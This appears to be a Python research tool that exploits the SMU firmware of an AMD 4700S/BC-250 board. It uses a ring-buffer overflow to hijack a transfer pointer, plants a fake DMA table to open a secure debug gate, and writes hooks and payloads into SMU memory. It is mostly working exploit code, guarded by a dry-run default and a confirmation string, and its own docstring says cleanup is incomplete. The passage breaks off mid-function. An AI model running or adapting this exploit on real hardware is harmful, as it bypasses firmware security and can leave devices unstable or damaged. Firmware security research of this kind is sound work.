#!/usr/bin/env python3
"""Guarded C03 runtime SMU-unlock runner.

Default mode writes only a JSON/text dry-run plan to stdout. With both
``--execute`` and the exact confirmation string, the tool may issue volatile
mailbox/SMU-SRAM commands through the existing BC-250 queue library. It never
programs SPI, modifies BIOS, replaces signed firmware, or persists state.

The tool targets 4700S C03 PMFW 0.46.D.0. Several post-exploit cleanup values
remain unported, so it records evidence and does not claim full safe cleanup.
Do not run the execute mode against a BC-250.
"""

from __future__ import annotations

import argparse
import ctypes
import hashlib
import json
import struct
import sys
import time
from pathlib import Path
from typing import Any


ROOT = Path(__file__).resolve().parents[1]
SOURCES = ROOT / "sources/bc250-smu-unlock"
sys.path.insert(0, str(SOURCES))

from bc250_smu import Bc250Mailbox, Bc250Smu  # type: ignore  # noqa: E402
from bc250_smu.errors import SmuError  # type: ignore  # noqa: E402


CANDIDATE_DIR = ROOT / "extracted/patch-candidates/c03-rpc-volatile"
HOOK_PATH = CANDIDATE_DIR / "hook.bin"
STUB_PATH = CANDIDATE_DIR / "rpc_stub.bin"
WAKE_STAGE_DIR = CANDIDATE_DIR / "wake-stage-sideband-clear"
WAKE_PAYLOAD_PATH = WAKE_STAGE_DIR / "wake_stage_sideband.bin"
LOOPBACK_PROBE_DIR = CANDIDATE_DIR / "rpc-loopback-probe"
LOOPBACK_PROBE_PATH = LOOPBACK_PROBE_DIR / "rpc_loopback_probe.bin"
LOOPBACK_MAGIC_ARG = 0xC03FA11
LOOPBACK_EXPECTED_RESULT = 0xC03FA11
MAGIC_RETURN_DIR = CANDIDATE_DIR / "rpc-magic-return"
MAGIC_RETURN_PATH = MAGIC_RETURN_DIR / "rpc_magic_return.bin"
MAGIC_RETURN_MAGIC = 0x5EC01A2

RING_BASE = 0x184C0
RING_REGION_LENGTH = 0x0790  # all 4*30 16-byte slots plus four dword counters
RING_INDEX = 243
SUBQUEUE4_COUNTER = 0x18C4C
SECURE_PROBE_ADDRESS = 0x0115A870
TRANSFER_POINTER = 0x193F4
DEBUG_GATE = 0x7AF4
NEW_ENTRY_ADDRESS = DEBUG_GATE - 4
SCRATCH_BLOCK = 0x12080
SCRATCH_BLOCK_LENGTH = 0x20
PAYLOAD_FUNCTION = 0x12100
HOOK_ADDRESS = 0x1BA62
HOOK_ORIGINAL = bytes.fromhex("AD02B2")
RPC_TRIGGER_QUEUE_MESSAGE = (3, 0x22)
RPC_INVALID_SELECTOR = 0x7F
CONFIRMATION = "RUN-C03-VOLATILE-NOT-FLASHABLE"
LOWER_BOUND_CANDIDATE = 0x3104
C03_PRECONFIG_FIRST = 0x23A44
C03_PRECONFIG_SECOND = 0x23D28
C03_PRECONFIG_THIRD = 0x22F14
C03_THIRD_DEFAULT_SELECTOR = 25


class GuardedRunnerError(RuntimeError):
    pass


def sha256(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def ring_pointer_arm(arguments: list[Any]) -> list[int]:
    """Validate and normalize a Q2:0x23 pointer-arm entry."""
    if len(arguments) != 4:
        raise ValueError("a ring entry has four dword arguments")
    first, second, third, fourth = arguments
    if isinstance(third, str):
        third = int(third, 0)
    if any(not isinstance(item, int) or not 0 <= item < 1 << 32 for item in (first, second, third, fourth)):
        raise ValueError("every ring argument must fit in a dword")
    command = fourth >> 24
    subqueue = fourth & 0xFFFFFF
    if command != 1 or subqueue not in (1, 4):
        raise ValueError("pointer arm requires command 1 and subqueue 1; fills use subqueue 4")
    return [first, second, third, fourth]


def stream_pointer_takeover(pointer_value: int) -> list[list[int]]:
    """Model only a fresh-cursor, first-pass ring overflow stream."""
    stream: list[list[int]] = []
    fill = [0, 0, 0, 0x01000004]
    overflow = [RING_INDEX, 0, 0, 0x01000004]
    arm = ring_pointer_arm([0, 0, pointer_value, 0x01000001])
    stream.extend([fill] * 30)
    stream.append(overflow)
    stream.append(arm)
    return stream


def choose_dead_zone(reads: dict[int, bytes], lower_bound: int | None = None) -> int:
    """Choose P with the upstream cumulative-buffer scan.

    ``reads`` keys are chunk bases from :func:`dead_zone_reads`. Chunks are
    prepended from high to low. For each chunk, candidates run from
    ``debug_gate-0x20`` down through the larger of the floor and
    ``chunk_base+0x1c``, and each requires 32 zero bytes. This preserves the
    upstream behavior for candidates spanning chunk boundaries and prevents a
    below-floor selection.
    """
    if not reads:
        raise GuardedRunnerError("no dead-zone chunks were supplied")
    addresses = sorted(reads, reverse=True)
    debug_gate = addresses[0] + 72
    floor = LOWER_BOUND_CANDIDATE if lower_bound is None else lower_bound
    if any(current - following != 72 for current, following in zip(addresses, addresses[1:])):
        raise GuardedRunnerError("dead-zone chunks must be contiguous descending 72-byte reads")
    buffer = b""
    anchor = None
    for address in addresses:
        payload = reads[address]
        if len(payload) != 72:
            raise GuardedRunnerError(f"chunk {address:#x} is not 72 bytes")
        buffer = payload + buffer
        anchor = address
        candidate_floor = max(floor, address + 0x1C)
        for candidate in range(debug_gate - 0x20, candidate_floor - 1, -4):
            start = candidate - 0x1C
            end = candidate + 0x20
            if start < anchor or end > anchor + len(buffer):
                continue
            if not any(buffer[start - anchor:end - anchor]):
                return candidate
    raise GuardedRunnerError("no qualifying zero region")


def dead_zone_reads(debug_gate: int, lower_bound: int) -> list[int]:
    if lower_bound < 0x3104 or debug_gate <= lower_bound:
        raise ValueError("unsafe/unordered lower bound")
    return list(range(debug_gate - 72, lower_bound - 72, -72))


CREDIT_SELECTOR_ADDRESS = 0x09130800
CREDIT_TARGETS = (
    (0x09109DCC, 24, 0, 0x7F000000),
    (0x09109DD4, 24, 1, 0x7F000000),
    (0x09109DD8, 23, 2, 0x3F800000),
)
CREDIT_LOOP_TARGETS = 16
CREDIT_LOCAL_TO_FABRIC_DELTA = 0x08000000


def insert_bits(word: int, byte: int, offset: int, mask: int) -> int:
    return (word & ~mask) | ((byte << offset) & mask)


def host_credit_transactions() -> list[dict[str, int]]:
    transactions: list[dict[str, int]] = []
    for index in range(CREDIT_LOOP_TARGETS):
        transactions.append({"kind": "write32", "address": CREDIT_SELECTOR_ADDRESS, "value": index})
        for address, offset, byte, mask in CREDIT_TARGETS:
            transactions.append(
                {
                    "kind": "rmw_insert",
                    "address": address,
                    "byte": byte,
                    "offset": offset,
                    "mask": mask,
                }
            )
    assert len(transactions) == CREDIT_LOOP_TARGETS * 4
    return transactions


def fake_transfer_table(dead_zone: int, fake_key: int = 0x13) -> bytes:
    if dead_zone & 3:
        raise ValueError("P must be dword aligned")
    words_until_new_entry = (NEW_ENTRY_ADDRESS - (dead_zone + 0x18)) // 4
    if words_until_new_entry <= 0 or words_until_new_entry > 0xFFFF:
        raise ValueError("P does not leave a valid bridging run to the new entry")
    words = [1, 0, 0, 0, 0, 0, fake_key | (words_until_new_entry << 16), 0]
    return struct.pack("<8I", *words)


class C03VolatileUnlocker:
    """Explicit-command wrapper around the existing Bc250Smu primitives."""

    def __init__(self, smu: Bc250Smu, log_prefix: str = "[c03-unlock]") -> None:
        self.smu = smu
        self.prefix = log_prefix
        self.saved: dict[str, Any] = {}
        self.subqueue4_cursor = 0

    def _log(self, message: str) -> None:
        print(f"{self.prefix} {message}", flush=True)

    def alive(self) -> bool:
        return self.smu.alive()

    def secure_access_enabled(self) -> bool:
        status, _ = self.smu.sec_smn_read32(SECURE_PROBE_ADDRESS)
        return status != Bc250Mailbox.SMU_RETURN_REJECTED_PREREQ

    def capture_preflight(self) -> dict[str, Any]:
        gate = struct.unpack("<I", self.smu.smu_read(DEBUG_GATE, 1))[0]
        entry = struct.unpack("<I", self.smu.smu_read(NEW_ENTRY_ADDRESS, 1))[0]
        transfer_pointer = struct.unpack("<I", self.smu.smu_read(TRANSFER_POINTER, 1))[0]
        self.saved.update(
            {
                "debug_gate": gate,
                "new_entry": entry,
                "transfer_pointer": transfer_pointer,
            }
        )
        result = {
            "alive": self.alive(),
            "secure_access": self.secure_access_enabled(),
            "debug_gate": f"{gate:#010x}",
            "new_entry": f"{entry:#010x}",
            "transfer_pointer": f"{transfer_pointer:#010x}",
        }
        self._log("preflight " + json.dumps(result, sort_keys=True))
        return result

    def snapshot_live_state(self) -> dict[str, Any]:
        """Observe state without storing preflight/rollback values again."""
        gate = struct.unpack("<I", self.smu.smu_read(DEBUG_GATE, 1))[0]
        entry = struct.unpack("<I", self.smu.smu_read(NEW_ENTRY_ADDRESS, 1))[0]
        transfer_pointer = struct.unpack("<I", self.smu.smu_read(TRANSFER_POINTER, 1))[0]
        return {
            "alive": self.alive(),
            "debug_gate": f"{gate:#010x}",
            "new_entry": f"{entry:#010x}",
            "secure_access": self.secure_access_enabled(),
            "transfer_pointer": f"{transfer_pointer:#010x}",
        }

    def snapshot_ring_state(self) -> bytes:
        """Capture all Q2 ring slots and counters before mutation."""
        if "ring_state_before" in self.saved:
            raise GuardedRunnerError("ring state was already captured")
        words_total = RING_REGION_LENGTH // 4
        pieces: list[bytes] = []
        offset = 0
        while offset < words_total:
            count = min(18, words_total - offset)
            address = RING_BASE + offset * 4
            pieces.append(self.smu.smu_read(address, count))
            offset += count
        ring_before = b"".join(pieces)
        if len(ring_before) != RING_REGION_LENGTH:
            raise GuardedRunnerError("ring snapshot has unexpected size")
        self.saved["ring_state_before"] = ring_before
        self.saved["subqueue4_cursor_before"] = ring_before[0x78C]
        self.subqueue4_cursor = self.saved["subqueue4_cursor_before"]
        self._log(
            f"ring snapshot {RING_REGION_LENGTH} bytes; "
            f"subqueue4 cursor before={ring_before[0x78C]:#x}"
        )
        return ring_before

    def discover_dead_zone(self, lower_bound: int = LOWER_BOUND_CANDIDATE) -> tuple[int, dict[int, bytes]]:
        reads: dict[int, bytes] = {}
        for address in dead_zone_reads(DEBUG_GATE, lower_bound):
            reads[address] = self.smu.smu_read(address, 18)
            self._log(f"dead-zone read {address:#x}: {reads[address].hex()}")
        return choose_dead_zone(reads, lower_bound), reads

    def overwrite_transfer_pointer(self, value: int) -> None:
        if self.subqueue4_cursor not in range(30):
            counter = struct.unpack(
                "<I", self.smu.smu_read(SUBQUEUE4_COUNTER, 1)
            )[0]
            self.subqueue4_cursor = counter & 0xFF
        if self.subqueue4_cursor not in range(30):
            raise GuardedRunnerError(
                f"invalid live ring cursor {self.subqueue4_cursor:#x}"
            )
        fill_count = 30 - self.subqueue4_cursor
        self._log(
            f"subqueue4 cursor={self.subqueue4_cursor}; "
            f"cursor={self.subqueue4_cursor}; fills={fill_count}"
        )
        stream = ([[0, 0, 0, 0x01000004]] * fill_count +
                  [[RING_INDEX, 0, 0, 0x01000004],
                   ring_pointer_arm([0, 0, value, 0x01000001])])
        for index, arguments in enumerate(stream):
            self._log(f"Q2:0x23 #{index:02d} args={[f'{v:#x}' for v in arguments]}")
            self.smu.q2_0x23_append(arguments)
        self.subqueue4_cursor = 2

    def stage_and_transfer(self, physical_address: int) -> None:
        if physical_address & 0xFFF:
            raise GuardedRunnerError("DMA backing page must be page aligned")
        dead_zone = self.saved.get("chosen_dead_zone")
        if dead_zone is None:
            raise GuardedRunnerError("discover the dead zone first")
        table = fake_transfer_table(dead_zone)
        virtual = self.saved["virtual_dma_page"]
        ctypes.memmove(virtual, table, len(table))

        empty_table_pointer = dead_zone - 0x1C
        self.overwrite_transfer_pointer(empty_table_pointer)
        self.smu.transfer_engine_dram2smu(
            physical_address >> 32,
            physical_address & 0xFFFFFFFF,
            len(table) // 4,
            3,
        )
        self.smu.transfer_engine_smu2dram(
            physical_address >> 32,
            physical_address & 0xFFFFFFFF,
            len(table) // 4,
        )
        landed = ctypes.string_at(virtual, len(table))
        self.saved["fake_table_landed"] = landed.hex()
        if landed != table:
            raise GuardedRunnerError("fake transfer table readback mismatch")
        self._log(f"fake table verified at P={dead_zone:#x}")

        ctypes.memset(virtual, 0, 4)
        self.overwrite_transfer_pointer(dead_zone)
        one_word = struct.pack("<I", 0)
        ctypes.memmove(virtual, one_word, len(one_word))
        self.smu.transfer_engine_dram2smu(
            physical_address >> 32,
            physical_address & 0xFFFFFFFF,
            1,
            0x37,
        )
        self._log("keyed transfer issued; deferring gate read to secure Q3 probe")
        self.saved["gate_opened"] = False
        self.saved["transfer_armed"] = True

    def restore_transfer_pointer(self) -> None:
        original = self.saved.get("transfer_pointer")
        if original is None:
            raise GuardedRunnerError("no original transfer pointer was captured")
        self.smu.sec_set_write_ptr(TRANSFER_POINTER)
        self.smu.sec_write_through32(original)
        restored = struct.unpack("<I", self.smu.smu_read(TRANSFER_POINTER, 1))[0]
        self._log(f"transfer pointer restored to {restored:#010x}")

    def restore_ring_state(self) -> None:
        ring_before = self.saved.get("ring_state_before")
        if ring_before is None:
            raise GuardedRunnerError("no original ring snapshot was captured")
        if not self.saved.get("gate_opened"):
            raise GuardedRunnerError("ring restore needs the secure write path")
        self.smu.smu_write_bytes(RING_BASE, ring_before)
        current = self.smu.smu_read_bytes(RING_BASE, RING_REGION_LENGTH)
        if current != ring_before:
            for index, (expected, actual) in enumerate(zip(ring_before, current)):
                if expected != actual:
                    raise GuardedRunnerError(
                        f"ring restore mismatch at {RING_BASE + index:#x}: "
                        f"want {expected:#04x}, got {actual:#04x}"
                    )
            raise GuardedRunnerError("ring restore mismatch")
        self.subqueue4_cursor = self.saved.get("subqueue4_cursor_before", 0)
        self._log(f"C03 ring/counters restored ({RING_REGION_LENGTH} bytes)")

    def restore_debug_gate(self) -> None:
        original = self.saved.get("debug_gate")
        if original is None:
            raise GuardedRunnerError("no original debug gate was captured")
        if not self.saved.get("gate_opened"):
            raise GuardedRunnerError("gate restore needs the secure write path")
        self.smu.sec_set_write_ptr(DEBUG_GATE)
        self.smu.sec_write_through32(original)
        restored = struct.unpack("<I", self.smu.smu_read(DEBUG_GATE, 1))[0]
        if restored != original:
            raise GuardedRunnerError(
                f"debug gate restore mismatch: want {original:#x}, got {restored:#x}"
            )
        self.saved.pop("gate_opened", None)
        self._log(f"debug gate restored to {restored:#010x}")

    def install_runtime_code_if_requested(self, payload_kind: str = "wake") -> dict[str, Any]:
        stub = STUB_PATH.read_bytes()
        hook = HOOK_PATH.read_bytes()
        if payload_kind == "loopback":
            payload = LOOPBACK_PROBE_PATH.read_bytes()
            expected_payload_length = 2
        elif payload_kind == "magic_return":
            payload = MAGIC_RETURN_PATH.read_bytes()
            expected_payload_length = 6
        elif payload_kind == "wake":
            payload = WAKE_PAYLOAD_PATH.read_bytes()
            expected_payload_length = 265
        elif payload_kind == "preconfig":
            payload = b""
            expected_payload_length = 0
        else:
            raise ValueError(f"unknown payload kind: {payload_kind}")
        if len(stub) != 72 or len(hook) != 3 or len(payload) != expected_payload_length:
            raise GuardedRunnerError("candidate artifact size mismatch")
        if payload_kind == "wake" and not any(payload):
            raise GuardedRunnerError("wake payload unexpectedly empty")

        stub_site = PAYLOAD_FUNCTION - 0x100
        payload_site = PAYLOAD_FUNCTION
        stub_before = self.smu.smu_read_bytes(stub_site, len(stub))
        hook_before = self.smu.smu_read_bytes(HOOK_ADDRESS, len(hook))
        payload_before = self.smu.smu_read_bytes(payload_site, len(payload))
        evidence = {
            "stub_before": stub_before.hex(),
            "hook_before": hook_before.hex(),
            "payload_before": payload_before.hex(),
            "stub_expected_zero": not any(stub_before),
            "hook_expected_original": hook_before == HOOK_ORIGINAL,
        }
        if not evidence["stub_expected_zero"]:
            raise GuardedRunnerError("RPC stub site is not in its expected zero state")
        if not evidence["hook_expected_original"]:
            raise GuardedRunnerError("hook site does not match the C03 disassembly")
        if payload_kind == "wake" and any(payload_before):
            raise GuardedRunnerError("wake payload site is not zero-filled")

        self.smu.smu_write_bytes(stub_site, stub)
        if payload:
            self.smu.smu_write_bytes(payload_site, payload)
        self.smu.smu_write_bytes(HOOK_ADDRESS, hook)
        stub_written = self.smu.smu_read_bytes(stub_site, len(stub))
        payload_written = self.smu.smu_read_bytes(payload_site, len(payload)) if payload else b""
        hook_written = self.smu.smu_read_bytes(HOOK_ADDRESS, len(hook))
        if stub_written != stub or payload_written != payload or hook_written != hook:
            raise GuardedRunnerError("candidate runtime write/readback mismatch before RPC")
        self.saved["stub_before"] = stub_before
        self.saved["hook_before"] = hook_before
        self.saved["payload_before"] = payload_before
        self.saved["payload_kind"] = payload_kind
        self._log(f"volatile C03 RPC/stub/hook/{payload_kind or 'no-custom-payload'} installed and verified")
        return {**evidence, "written_verified": True}

    def _invoke_scratch(self, function_address: int, *args: int) -> dict[str, Any]:
        if len(args) > 5:
            raise ValueError("RPC supports five arguments")
        stub_site = PAYLOAD_FUNCTION - 0x100
        stub = STUB_PATH.read_bytes()
        if self.smu.smu_read_bytes(stub_site, len(stub)) != stub:
            raise GuardedRunnerError("installed RPC stub changed before invocation")
        payload_kind = self.saved.get("payload_kind")
        if payload_kind in ("loopback", "magic_return"):
            payload = LOOPBACK_PROBE_PATH.read_bytes()
            if payload_kind == "magic_return":
                payload = MAGIC_RETURN_PATH.read_bytes()
            if self.smu.smu_read_bytes(PAYLOAD_FUNCTION, len(payload)) != payload:
                raise GuardedRunnerError("installed payload changed before invocation")
        elif payload_kind == "wake":
            payload = WAKE_PAYLOAD_PATH.read_bytes()
            if self.smu.smu_read_bytes(PAYLOAD_FUNCTION, len(payload)) != payload:
                raise GuardedRunnerError("installed payload changed before invocation")
        scratch_before = self.smu.smu_read_bytes(SCRATCH_BLOCK, SCRATCH_BLOCK_LENGTH)
        block = struct.pack("<I", function_address)
        block += b"".join(struct.pack("<I", argument) for argument in args)
        block += b"\x00" * (0x18 - len(block))
        self.smu.smu_write_bytes(SCRATCH_BLOCK, block)
        status, response_argument = self.smu.send_message(
            *RPC_TRIGGER_QUEUE_MESSAGE, [RPC_INVALID_SELECTOR], check_status=False
        )
        result = struct.unpack("<I", self.smu.smu_read_bytes(SCRATCH_BLOCK + 0x18, 4))[0]
        self.smu.smu_write_bytes(SCRATCH_BLOCK, scratch_before)
        scratch_after = self.smu.smu_read_bytes(SCRATCH_BLOCK, SCRATCH_BLOCK_LENGTH)
        if scratch_after != scratch_before:
            raise GuardedRunnerError("scratch restore mismatch after RPC")
        evidence = {
            "status": f"{status:#x}",
            "response_argument": f"{response_argument:#x}",
            "arguments": [f"{argument:#x}" for argument in args],
            "result": f"{result:#x}",
            "scratch_before": scratch_before.hex(),
            "scratch_after": scratch_after.hex(),
            "scratch_restored": True,
        }
        self._log(f"payload status={status:#x} result={result:#x}")
        return evidence

    def invoke_payload(self, *args: int) -> dict[str, Any]:
        payload_kind = self.saved.get("payload_kind")
        if payload_kind not in ("loopback", "magic_return", "wake"):
            raise GuardedRunnerError("no compatible custom payload was installed")
        return self._invoke_scratch(PAYLOAD_FUNCTION, *args)

    def invoke_native_preconfig_step(self, function_address: int, *args: int) -> dict[str, Any]:
        if function_address not in (C03_PRECONFIG_FIRST, C03_PRECONFIG_SECOND):
            if function_address != C03_PRECONFIG_THIRD:
                raise GuardedRunnerError("function is outside the native preconfig allow-list")
            if len(args) != 2:
                raise GuardedRunnerError("the third helper requires explicit selector and value arguments")
            if self.saved.get("native_preconfig_first") is None or self.saved.get("native_preconfig_second") is None:
                raise GuardedRunnerError("run both stock preparation helpers before the third helper")
            if args[0] != C03_THIRD_DEFAULT_SELECTOR:
                raise GuardedRunnerError(f"third-helper selector is fixed to {C03_THIRD_DEFAULT_SELECTOR}")
            if not 0 <= args[1] < 1 << 32:
                raise GuardedRunnerError("third-helper value must fit a dword")
        if self.saved.get("payload_kind") != "preconfig":
            raise GuardedRunnerError("native preconfig mode was not installed")
        evidence = self._invoke_scratch(function_address, *args)
        key = {
            C03_PRECONFIG_FIRST: "native_preconfig_first",
            C03_PRECONFIG_SECOND: "native_preconfig_second",
            C03_PRECONFIG_THIRD: "native_preconfig_third",
        }[function_address]
        self.saved[key] = evidence
        return evidence

    def restore_installed_regions(self) -> None:
        stub_site = PAYLOAD_FUNCTION - 0x100
        payload_site = PAYLOAD_FUNCTION
        for site, saved_key in (
            (stub_site, "stub_before"),
            (payload_site, "payload_before"),
            (HOOK_ADDRESS, "hook_before"),
        ):
            data = self.saved.get(saved_key)
            if data is None or not data:
                continue
            self.smu.smu_write_bytes(site, data)
            current = self.smu.smu_read_bytes(site, len(data))
            if current != data:
                raise GuardedRunnerError(f"restore mismatch at {site:#x}")
        self._log("installed runtime regions restored from captured bytes")

    def restore_stock_like_state(self) -> list[str]:
        steps: list[str] = []
        self.restore_transfer_pointer()
        steps.append("transfer_pointer_restored")
        if "ring_state_before" in self.saved:
            self.restore_ring_state()
            steps.append("ring_state_restored")
        self.restore_installed_regions()
        steps.append("runtime_regions_restored")
        self.restore_debug_gate()
        steps.append("debug_gate_restored")
        return steps

    def execute_host_credit_loop(self) -> dict[str, Any]:
        """Objective step 5 host-side through the opened secure SMN window.

        Local ``0x0113xxxx`` maps to fabric ``0x0913xxxx`` with the same
        ``0x08000000`` page delta proven for ``0x0100b000→0x0900b000``; that
        page-boundary extrapolation is intentional and recorded.  Reads may
        return bus garbage (previous host paths saw ``0xffffffff``), so every
        write is verified by independent read-back and any mismatch aborts.
        """
        if not self.saved.get("gate_opened"):
            raise GuardedRunnerError("host credit loop requires the opened secure write path")
        results: list[dict[str, Any]] = []
        for index in range(CREDIT_LOOP_TARGETS):
            self.smu.smn_write32(CREDIT_SELECTOR_ADDRESS, index)
            selector_back = self.smu.smn_read32(CREDIT_SELECTOR_ADDRESS)
            results.append(
                {
                    "kind": "write32",
                    "address": f"{CREDIT_SELECTOR_ADDRESS:#x}",
                    "wrote": f"{index:#x}",
                    "readback": f"{selector_back:#x}",
                }
            )
            for address, offset, byte, mask in CREDIT_TARGETS:
                current = self.smu.smn_read32(address)
                updated = insert_bits(current, byte, offset, mask)
                self.smu.smn_write32(address, updated)
                readback = self.smu.smn_read32(address)
                if readback != updated:
                    raise GuardedRunnerError(
                        f"credit verify failed at {address:#x}: wrote {updated:#x}, read {readback:#x}"
                    )
                results.append(
                    {
                        "kind": "rmw_insert",
                        "address": f"{address:#x}",
                        "before": f"{current:#010x}",
                        "wrote": f"{updated:#010x}",
                        "readback": f"{readback:#010x}",
                    }
                )
        self._log(f"host credit loop complete: {len(results)} verified transactions")
        return {"verified_transactions": len(results), "results": results}


def prepare_executor(execute: bool, confirmation: str | None, bdf: str) -> tuple[Bc250Smu | None, C03VolatileUnlocker | None]:
    if not execute:
        return None, None
    if confirmation != CONFIRMATION:
        raise GuardedRunnerError(f"confirmation must be exactly {CONFIRMATION!r}")
    executor = Bc250Smu(bdf=bdf)
    return executor, C03VolatileUnlocker(executor)


def allocate_page() -> tuple[int, int]:
    libc = ctypes.CDLL("libc.so.6")
    libc.mmap.restype = ctypes.c_void_p
    libc.mmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_long]
    libc.mlock.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    libc.munlock.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    libc.munmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    size = 4096
    virtual = libc.mmap(None, size, 3, 0x22, -1, 0)
    if not virtual or virtual in (-1, 2**64 - 1):
        raise GuardedRunnerError("mmap failed")
    if libc.mlock(ctypes.c_void_p(virtual), size):
        libc.munmap(ctypes.c_void_p(virtual), size)
        raise GuardedRunnerError("mlock failed")
    with open("/proc/self/pagemap", "rb") as page_map:
        page_map.seek((virtual // size) * 8)
        entry = struct.unpack("<Q", page_map.read(8))[0]
    if not entry & (1 << 63):
        libc.munlock(ctypes.c_void_p(virtual), size)
        libc.munmap(ctypes.c_void_p(virtual), size)
        raise GuardedRunnerError("page frame unavailable")
    return virtual, (entry & ((1 << 55) - 1)) * size


def release_page(virtual: int) -> None:
    libc = ctypes.CDLL("libc.so.6")
    libc.munlock.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    libc.munmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    libc.munlock(ctypes.c_void_p(virtual), 4096)
    libc.munmap(ctypes.c_void_p(virtual), 4096)


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--bdf", default="0000:00:00.0", help="PCI root BDF hosting the SMU mailbox")
    parser.add_argument("--lower-bound", type=lambda value: int(value, 0), default=LOWER_BOUND_CANDIDATE, help="dead-zone scan floor; C03 native boundary is 0x3104")
    parser.add_argument("--payload-kind", choices=("none", "loopback", "magic_return", "preconfig", "wake"), default="none", help="volatile RPC tier to stage after the gate opens; default is none")
    parser.add_argument("--invoke-third-helper", action="store_true", help="after both stock prep helpers, invoke C03 0x22f14 with selector 25 and an explicit value")
    parser.add_argument("--third-value", type=lambda value: int(value, 0), help="explicit dword operand for the third helper; required with --invoke-third-helper")
    parser.add_argument("--host-credit-loop", action="store_true", help="after gate open, execute objective step 5 host-side over secure SMN writes")
    parser.add_argument("--keep-runtime-installed", action="store_true", help="skip restoring staged code/regions after use")
    parser.add_argument("--invoke-payload", action="store_true", help="call staged payload 0x12100 once; loopback is preferred")
    parser.add_argument("--execute", action="store_true", help="permit volatile mailbox/SMU SRAM operations")
    parser.add_argument("--confirm", metavar="TEXT", help=f"must be exactly {CONFIRMATION} with --execute")
    parser.add_argument("--do-not-restore-transfer-pointer", action="store_true", help="post-mortem-only deviation")
    parser.add_argument("--do-not-restore-ring-state", action="store_true", help="post-mortem-only deviation")
    parser.add_argument("--do-not-restore-debug-gate", action="store_true", help="post-mortem-only deviation")
    parser.add_argument("--leave-unlocked", action="store_true", help="volatile post-mortem mode: preserve gate/table state and skip cleanup")
    return parser


def run_execute(namespace: argparse.Namespace) -> dict[str, Any]:
    # These options write GPU state for which this runner has no verified
    # rollback. Refuse before opening the PCI mailbox or touching the SMU.
    # Keep the offline payload and transaction-plan artifacts for research,
    # but do not expose these irreversible stages as executable yet.
    if namespace.host_credit_loop:
        raise GuardedRunnerError(
            "host credit loop is disabled: original indexed register values "
            "are not restored; no hardware was touched"
        )
    if namespace.payload_kind == "wake" and namespace.invoke_payload:
        raise GuardedRunnerError(
            "wake payload invocation is disabled: timing, request, post-ack, "
            "sideband, and GTS state are not restored; no hardware was touched"
        )
    executor, unlocker = prepare_executor(True, namespace.confirm, namespace.bdf)
    assert executor is not None and unlocker is not None
    report: dict[str, Any] = {
        "mode": "volatile C03 runtime experiment",
        "flash_used": False,
        "preflight": {},
        "steps": [],
    }
    virtual = None
    try:
        report["preflight"] = unlocker.capture_preflight()
        if not report["preflight"]["alive"]:
            raise GuardedRunnerError("SMU is not alive; cold-cycle before trying")
        dead_zone, _ = unlocker.discover_dead_zone(namespace.lower_bound)
        unlocker.saved["chosen_dead_zone"] = dead_zone
        report["dead_zone"] = f"{dead_zone:#x}"
        unlocker.snapshot_ring_state()
        report["ring_state_before_subqueue4_cursor"] = (
            f"{unlocker.saved['subqueue4_cursor_before']:#x}"
        )
        virtual, physical = allocate_page()
        unlocker.saved["virtual_dma_page"] = virtual
        unlocker.stage_and_transfer(physical)
        time.sleep(0.2)
        secure_probes = []
        status = Bc250Mailbox.SMU_RETURN_REJECTED_PREREQ
        probe_value = 0
        for attempt in range(40):
            status, probe_value = unlocker.smu.sec_smn_read32(SECURE_PROBE_ADDRESS)
            secure_probes.append({"status": f"{status:#x}", "value": f"{probe_value:#010x}"})
            if status != Bc250Mailbox.SMU_RETURN_REJECTED_PREREQ:
                break
            time.sleep(0.05)
        report["secure_probe_attempts"] = secure_probes
        report["secure_probe"] = secure_probes[-1]
        if status == Bc250Mailbox.SMU_RETURN_REJECTED_PREREQ:
            raise GuardedRunnerError("gate remains closed; cold-cycle required")
        unlocker.saved["gate_opened"] = True
        report["steps"].append("gate_opened")

        if namespace.host_credit_loop:
            report["host_credit_loop"] = unlocker.execute_host_credit_loop()
            report["steps"].append("host_credit_loop_executed")

        if namespace.payload_kind != "none":
            payload_kind = namespace.payload_kind
            report["runtime_evidence"] = unlocker.install_runtime_code_if_requested(payload_kind)
            report["steps"].append("runtime_code_staged")
            if payload_kind == "preconfig":
                first = unlocker.invoke_native_preconfig_step(C03_PRECONFIG_FIRST)
                second = unlocker.invoke_native_preconfig_step(C03_PRECONFIG_SECOND)
                report["native_preconfig"] = [first, second]
                report["steps"].extend(["native_preconfig_first", "native_preconfig_second"])
                if namespace.invoke_third_helper:
                    if namespace.third_value is None:
                        raise GuardedRunnerError("--third-value is required with --invoke-third-helper")
                    third = unlocker.invoke_native_preconfig_step(
                        C03_PRECONFIG_THIRD,
                        C03_THIRD_DEFAULT_SELECTOR,
                        namespace.third_value,
                    )
                    report["native_preconfig_third"] = third
                    report["steps"].append("native_preconfig_third")
            if namespace.invoke_payload:
                if payload_kind == "preconfig":
                    raise GuardedRunnerError("preconfig uses native helpers; it has no custom payload to invoke")
                if payload_kind == "loopback":
                    args = [LOOPBACK_MAGIC_ARG]
                elif payload_kind == "magic_return":
                    args = [MAGIC_RETURN_MAGIC]
                else:
                    args = []
                rpc_evidence = unlocker.invoke_payload(*args)
                report["rpc_invocation"] = rpc_evidence
                if payload_kind == "loopback":
                    if int(rpc_evidence["result"], 16) != LOOPBACK_EXPECTED_RESULT:
                        raise GuardedRunnerError(
                            f"loopback returned {rpc_evidence['result']}; expected {LOOPBACK_EXPECTED_RESULT:#x}"
                        )
                    if int(rpc_evidence["status"], 16) != Bc250Mailbox.SMU_RETURN_OK:
                        raise GuardedRunnerError(f"loopback RPC status was {rpc_evidence['status']}")
                    report["steps"].append("loopback_verified")
                elif payload_kind == "magic_return":
                    if int(rpc_evidence["result"], 16) != MAGIC_RETURN_MAGIC:
                        raise GuardedRunnerError(
                            f"magic return echoed {rpc_evidence['result']}; expected {MAGIC_RETURN_MAGIC:#x}"
                        )
                    report["steps"].append("magic_return_verified")
                else:
                    report["steps"].append("wake_payload_invoked")
        if namespace.leave_unlocked:
